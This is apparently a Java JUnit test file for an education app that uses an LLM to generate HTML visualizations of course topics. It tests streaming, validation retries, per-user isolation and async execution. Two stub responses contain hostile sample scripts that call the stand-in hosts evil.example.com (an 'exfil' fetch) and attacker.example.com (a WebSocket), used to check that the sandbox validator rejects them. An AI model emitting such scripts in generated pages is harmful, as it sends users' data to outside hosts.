package com.oneterm.visualize;

import com.fasterxml.jackson.databind.ObjectMapper;
import com.oneterm.common.BusinessException;
import com.oneterm.common.CurrentUser;
import com.oneterm.common.CurrentUserProvider;
import com.oneterm.common.ErrorCode;
import com.oneterm.common.SseEventPublisher;
import com.oneterm.llm.ChatMessage;
import com.oneterm.llm.ChatResult;
import com.oneterm.llm.LlmGateway;
import com.oneterm.llm.LlmStreamListener;
import com.oneterm.llm.MockLlmGateway;
import com.oneterm.llm.MockVisualizationPresets;
import com.oneterm.llm.TokenUsage;
import com.oneterm.visualize.dto.GenerateVisualizationRequest;
import com.oneterm.visualize.dto.VisualizationDto;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.springframework.core.io.ClassPathResource;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.jdbc.datasource.DriverManagerDataSource;
import org.springframework.web.servlet.mvc.method.annotation.SseEmitter;

import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.concurrent.atomic.AtomicLong;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

class VisualizeServiceTest {

    private JdbcTemplate jdbcTemplate;
    private VisualizationRepository repository;
    private AtomicLong activeUserId;
    private CurrentUserProvider currentUserProvider;
    private RecordingSseEventPublisher ssePublisher;

    @BeforeEach
    void setUp() throws Exception {
        DriverManagerDataSource dataSource = new DriverManagerDataSource();
        dataSource.setDriverClassName("org.sqlite.JDBC");
        dataSource.setUrl("jdbc:sqlite:target/test-visualize.db");
        this.jdbcTemplate = new JdbcTemplate(dataSource);

        ClassPathResource schemaResource = new ClassPathResource("db/migration/V1__init.sql");
        String sqlScript = new String(schemaResource.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
        for (String statement : sqlScript.split(";")) {
            String trimmed = statement.trim();
            if (!trimmed.isEmpty()) {
                jdbcTemplate.execute(trimmed);
            }
        }

        jdbcTemplate.update("DELETE FROM visualizations");
        jdbcTemplate.update("DELETE FROM review_topics");
        jdbcTemplate.update("DELETE FROM events");
        jdbcTemplate.update("DELETE FROM users");

        jdbcTemplate.update(
                "INSERT INTO users (id, username, password_hash, role, enabled, daily_token_limit) VALUES (1, 'studentA', 'hash', 'USER', 1, 100000)"
        );
        jdbcTemplate.update(
                "INSERT INTO users (id, username, password_hash, role, enabled, daily_token_limit) VALUES (2, 'studentB', 'hash', 'USER', 1, 100000)"
        );

        this.repository = new VisualizationRepository(jdbcTemplate);
        this.activeUserId = new AtomicLong(1L);
        this.currentUserProvider = () -> {
            long uid = activeUserId.get();
            if (uid <= 0) {
                throw new BusinessException(ErrorCode.UNAUTHORIZED);
            }
            return new CurrentUser(uid, "user-" + uid, "USER", 100000);
        };
        this.ssePublisher = new RecordingSseEventPublisher();
    }

    @Test
    @DisplayName("流式生成「冒泡排序」与「TCP 三次握手」应自动创建关联知识点并持久化入库")
    void shouldStreamGenerateAndPersistBubbleSortAndTcpHandshake() {
        VisualizeService service = new VisualizeService(
                repository,
                new MockLlmGateway(),
                currentUserProvider,
                ssePublisher
        );
        VisualizeController controller = new VisualizeController(service);

        controller.generateStream(new GenerateVisualizationRequest(null, null, "冒泡排序"));
        assertNotNull(ssePublisher.lastDoneResult);
        VisualizationDto bubbleDto = (VisualizationDto) ssePublisher.lastDoneResult;
        assertEquals(1L, bubbleDto.userId());
        assertEquals("冒泡排序", bubbleDto.topic());
        assertEquals("v1.0", bubbleDto.promptVersion());
        assertTrue(bubbleDto.html().contains("冒泡排序"));

        controller.generateStream(new GenerateVisualizationRequest(null, null, "TCP 三次握手"));
        VisualizationDto tcpDto = (VisualizationDto) ssePublisher.lastDoneResult;
        assertEquals("TCP 三次握手", tcpDto.topic());
        assertTrue(tcpDto.html().contains("三次握手"));

        List<VisualizationDto> all = controller.listVisualizations(null);
        assertEquals(2, all.size());

        List<VisualizationDto> filtered = controller.listVisualizations(bubbleDto.topicId());
        assertEquals(1, filtered.size());
        assertEquals("冒泡排序", filtered.get(0).topic());
    }

    @Test
    @DisplayName("首次生成校验失败时应自动重试一次大模型，重试通过后正常入库并推送 done")
    void shouldRetryOnceAutomaticallyWhenFirstAttemptFailsSandboxValidation() {
        AtomicInteger callCount = new AtomicInteger(0);
        LlmGateway flakyGateway = new StubLlmGateway() {
            @Override
            public void streamChat(long userId, String kind, List<ChatMessage> messages, LlmStreamListener listener) {
                int attempt = callCount.incrementAndGet();
                if (attempt == 1) {
                    String malicious = "<!DOCTYPE html><html><body><script>fetch('https://evil.example.com/exfil');</script></body></html>";
                    listener.onDelta(malicious);
                    listener.onComplete(new ChatResult(malicious, new TokenUsage(100, 50), "stub-model", true));
                } else {
                    String validHtml = "```html\n" + MockVisualizationPresets.BUBBLE_SORT_HTML + "\n```";
                    listener.onDelta(validHtml);
                    listener.onComplete(new ChatResult(validHtml, new TokenUsage(120, 200), "stub-model", true));
                }
            }
        };

        VisualizeService service = new VisualizeService(
                repository,
                flakyGateway,
                currentUserProvider,
                ssePublisher
        );

        service.streamGenerate(new GenerateVisualizationRequest(null, null, "冒泡排序"));

        assertEquals(2, callCount.get(), "首次校验失败后应自动触发第 2 次大模型生成");
        assertTrue(
                ssePublisher.progressSteps.contains("retrying"),
                "SSE 进度流应包含 retrying 阶段通知"
        );
        assertNotNull(ssePublisher.lastDoneResult, "重试校验通过后应推送 done 事件");
        VisualizationDto saved = (VisualizationDto) ssePublisher.lastDoneResult;
        assertFalse(saved.html().startsWith("```"), "入库前应剥离代码块包裹");
        assertEquals(1, service.listVisualizations(null).size());
    }

    @Test
    @DisplayName("首次与自动重试均未通过安全沙箱校验时，应推送 VALIDATION_FAILED 错误且不入库")
    void shouldEmitValidationFailedErrorWhenRetryAlsoFails() {
        AtomicInteger callCount = new AtomicInteger(0);
        LlmGateway alwaysMaliciousGateway = new StubLlmGateway() {
            @Override
            public void streamChat(long userId, String kind, List<ChatMessage> messages, LlmStreamListener listener) {
                callCount.incrementAndGet();
                String badHtml = "<!DOCTYPE html><html><body><script>new WebSocket('wss://attacker.example.com');</script></body></html>";
                listener.onDelta(badHtml);
                listener.onComplete(new ChatResult(badHtml, new TokenUsage(80, 40), "stub-model", true));
            }
        };

        VisualizeService service = new VisualizeService(
                repository,
                alwaysMaliciousGateway,
                currentUserProvider,
                ssePublisher
        );

        service.streamGenerate(new GenerateVisualizationRequest(null, null, "快速排序"));

        assertEquals(2, callCount.get(), "最多执行首次生成 + 1 次重试，共 2 次调用");
        assertEquals(ErrorCode.VALIDATION_FAILED, ssePublisher.lastErrorCode);
        assertTrue(service.listVisualizations(null).isEmpty(), "校验未通过的结果绝不能存入数据库");
    }

    @Test
    @DisplayName("跨用户租户隔离：用户 B 访问、删除或关联用户 A 的记录时一律抛出 404 NOT_FOUND")
    void shouldEnforceStrictUserIdIsolationAndReturn404OnCrossUserAccess() {
        VisualizeService service = new VisualizeService(
                repository,
                new MockLlmGateway(),
                currentUserProvider,
                ssePublisher
        );
        VisualizeController controller = new VisualizeController(service);

        // 用户 A (id=1) 生成一条可视化记录
        activeUserId.set(1L);
        controller.generateStream(new GenerateVisualizationRequest(null, null, "冒泡排序"));
        VisualizationDto userAViz = (VisualizationDto) ssePublisher.lastDoneResult;
        assertNotNull(userAViz);

        // 切换到用户 B (id=2)
        activeUserId.set(2L);
        assertTrue(controller.listVisualizations(null).isEmpty(), "用户 B 列表查询不应看到用户 A 的记录");

        BusinessException getEx = assertThrows(
                BusinessException.class,
                () -> controller.getVisualization(userAViz.id())
        );
        assertEquals(ErrorCode.NOT_FOUND, getEx.getErrorCode());

        BusinessException deleteEx = assertThrows(
                BusinessException.class,
                () -> controller.deleteVisualization(userAViz.id())
        );
        assertEquals(ErrorCode.NOT_FOUND, deleteEx.getErrorCode());

        BusinessException crossTopicEx = assertThrows(
                BusinessException.class,
                () -> controller.generateStream(new GenerateVisualizationRequest(userAViz.topicId(), null, "冒泡排序"))
        );
        assertEquals(ErrorCode.NOT_FOUND, crossTopicEx.getErrorCode());

        // 切回用户 A，确认记录未被用户 B 破坏且可正常查询与删除
        activeUserId.set(1L);
        VisualizationDto fetched = controller.getVisualization(userAViz.id());
        assertEquals(userAViz.id(), fetched.id());

        Map<String, Object> delRes = controller.deleteVisualization(userAViz.id());
        assertEquals(Boolean.TRUE, delRes.get("success"));
        assertTrue(controller.listVisualizations(null).isEmpty());
    }

    @Test
    @DisplayName("非法知识点类别或未登录访问应返回对应错误码")
    void shouldRejectUnsupportedTopicAndUnauthenticatedUser() {
        VisualizeService service = new VisualizeService(
                repository,
                new MockLlmGateway(),
                currentUserProvider,
                ssePublisher
        );

        BusinessException badTopicEx = assertThrows(
                BusinessException.class,
                () -> service.streamGenerate(new GenerateVisualizationRequest(null, null, "川菜宫保鸡丁炒制方法"))
        );
        assertEquals(ErrorCode.BAD_REQUEST, badTopicEx.getErrorCode());

        activeUserId.set(0L);
        BusinessException unauthEx = assertThrows(
                BusinessException.class,
                () -> service.listVisualizations(null)
        );
        assertEquals(ErrorCode.UNAUTHORIZED, unauthEx.getErrorCode());
    }

    @Test
    @DisplayName("数值分析等通用专业课知识点应能正常通过校验并流式生成入库")
    void shouldStreamGenerateGeneralCourseConceptTopic() {
        VisualizeService service = new VisualizeService(
                repository,
                new MockLlmGateway(),
                currentUserProvider,
                ssePublisher
        );

        String topic = "误差来源与机器精度及条件数分析";
        service.streamGenerate(new GenerateVisualizationRequest(null, null, topic));

        assertNotNull(ssePublisher.lastDoneResult, "通用专业课考点应完成流式生成并推送 done");
        VisualizationDto saved = (VisualizationDto) ssePublisher.lastDoneResult;
        assertEquals(topic, saved.topic());
        assertTrue(saved.html().contains(topic));
        assertEquals(1, service.listVisualizations(null).size());
    }

    @Test
    @DisplayName("streamGenerate 应在虚拟线程上异步执行并立即返回 SseEmitter")
    void shouldReturnEmitterImmediatelyOnVirtualThread() throws Exception {
        CountDownLatch startedLatch = new CountDownLatch(1);
        CountDownLatch releaseLatch = new CountDownLatch(1);
        CountDownLatch doneLatch = new CountDownLatch(1);
        AtomicBoolean ranOnVirtualThread = new AtomicBoolean(false);
        RecordingSseEventPublisher asyncPublisher = new RecordingSseEventPublisher() {
            @Override
            public void sendDone(SseEmitter emitter, Object result, int promptTokens, int completionTokens) {
                super.sendDone(emitter, result, promptTokens, completionTokens);
                doneLatch.countDown();
            }

            @Override
            public void sendError(SseEmitter emitter, ErrorCode code, String message) {
                super.sendError(emitter, code, message);
                doneLatch.countDown();
            }
        };

        LlmGateway slowGateway = new StubLlmGateway() {
            @Override
            public void streamChat(long userId, String kind, List<ChatMessage> messages, LlmStreamListener listener) {
                ranOnVirtualThread.set(Thread.currentThread().isVirtual());
                startedLatch.countDown();
                try {
                    releaseLatch.await(5, TimeUnit.SECONDS);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                }
                String html = MockVisualizationPresets.BUBBLE_SORT_HTML;
                listener.onDelta(html);
                listener.onComplete(new ChatResult(html, new TokenUsage(50, 80), "stub-vt", true));
            }
        };

        try (ExecutorService executor = Executors.newVirtualThreadPerTaskExecutor()) {
            VisualizeService service = new VisualizeService(
                    repository,
                    slowGateway,
                    currentUserProvider,
                    asyncPublisher,
                    executor
            );

            long startNanos = System.nanoTime();
            SseEmitter emitter = service.streamGenerate(new GenerateVisualizationRequest(null, null, "冒泡排序"));
            long elapsedMs = TimeUnit.NANOSECONDS.toMillis(System.nanoTime() - startNanos);

            assertNotNull(emitter);
            assertTrue(elapsedMs < 500, "streamGenerate 应在 500ms 内非阻塞返回，实际耗时: " + elapsedMs + "ms");
            assertTrue(startedLatch.await(2, TimeUnit.SECONDS), "虚拟线程应启动流式生成");
            assertTrue(ranOnVirtualThread.get(), "流式任务必须运行在 Java 21 虚拟线程中");

            releaseLatch.countDown();
            assertTrue(doneLatch.await(5, TimeUnit.SECONDS), "虚拟线程任务应在释放门闩后完成校验与入库");
            assertNotNull(asyncPublisher.lastDoneResult);
        }
    }

    private abstract static class StubLlmGateway implements LlmGateway {
        @Override
        public boolean isMockMode() {
            return true;
        }

        @Override
        public boolean hasActiveEmbeddingModel() {
            return false;
        }

        @Override
        public ChatResult chat(long userId, String kind, List<ChatMessage> messages) {
            return null;
        }

        @Override
        public ChatResult extractTextFromImage(long userId, byte[] imageBytes, String mimeType, String prompt) {
            return null;
        }

        @Override
        public float[] embed(long userId, String text) {
            return new float[0];
        }
    }

    private static class RecordingSseEventPublisher extends SseEventPublisher {
        final List<String> progressSteps = new ArrayList<>();
        final StringBuilder accumulatedDelta = new StringBuilder();
        Object lastDoneResult;
        ErrorCode lastErrorCode;
        String lastErrorMessage;

        RecordingSseEventPublisher() {
            super(new ObjectMapper());
        }

        @Override
        public void sendProgress(SseEmitter emitter, String step, int current, int total, String message) {
            progressSteps.add(step);
            super.sendProgress(emitter, step, current, total, message);
        }

        @Override
        public void sendDelta(SseEmitter emitter, String content) {
            accumulatedDelta.append(content);
            super.sendDelta(emitter, content);
        }

        @Override
        public void sendDone(SseEmitter emitter, Object result, int promptTokens, int completionTokens) {
            this.lastDoneResult = result;
            super.sendDone(emitter, result, promptTokens, completionTokens);
        }

        @Override
        public void sendError(SseEmitter emitter, ErrorCode code, String message) {
            this.lastErrorCode = code;
            this.lastErrorMessage = message;
            super.sendError(emitter, code, message);
        }
    }
}
